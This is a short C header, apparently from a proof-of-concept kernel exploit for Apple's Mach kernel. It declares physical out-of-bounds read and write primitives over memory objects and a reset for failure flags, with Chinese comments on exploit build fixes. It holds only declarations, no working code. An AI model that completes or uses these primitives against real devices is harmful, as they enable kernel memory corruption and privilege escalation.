#ifndef phys_oob_h
#define phys_oob_h

#include "common.h"

/* 全部改为「失败即返回错误」，不再 while(1) 卡死 */
kern_return_t initialize_physical_read_write(mach_vm_size_t contiguous_mapping_size);
kern_return_t physical_oob_read_mo(mach_port_t mo, mach_vm_offset_t mo_offset,
                                   uint64_t size, uint64_t offset, uint8_t* buffer);
kern_return_t physical_oob_read_mo_with_retry(mach_port_t memory_object,
                                              mach_vm_offset_t seeking_offset,
                                              uint64_t oob_size, uint64_t oob_offset,
                                              uint8_t* read_buffer);
kern_return_t physical_oob_write_mo(mach_port_t mo, mach_vm_offset_t mo_offset,
                                    uint64_t size, uint64_t offset, uint8_t* buffer);

/*
 * BUILD 52：把 give_up / map_fail 两个「粘滞失败标志」清零。
 * 必须在每一轮物理 OOB 开始前调用（poc.c 的 pe_v1 轮循环里），
 * 否则 free 线程一次瞬时 map 失败就会永久短路后续所有读写。
 */
void physical_oob_gate_reset(const char* who);

#endif /* phys_oob_h */
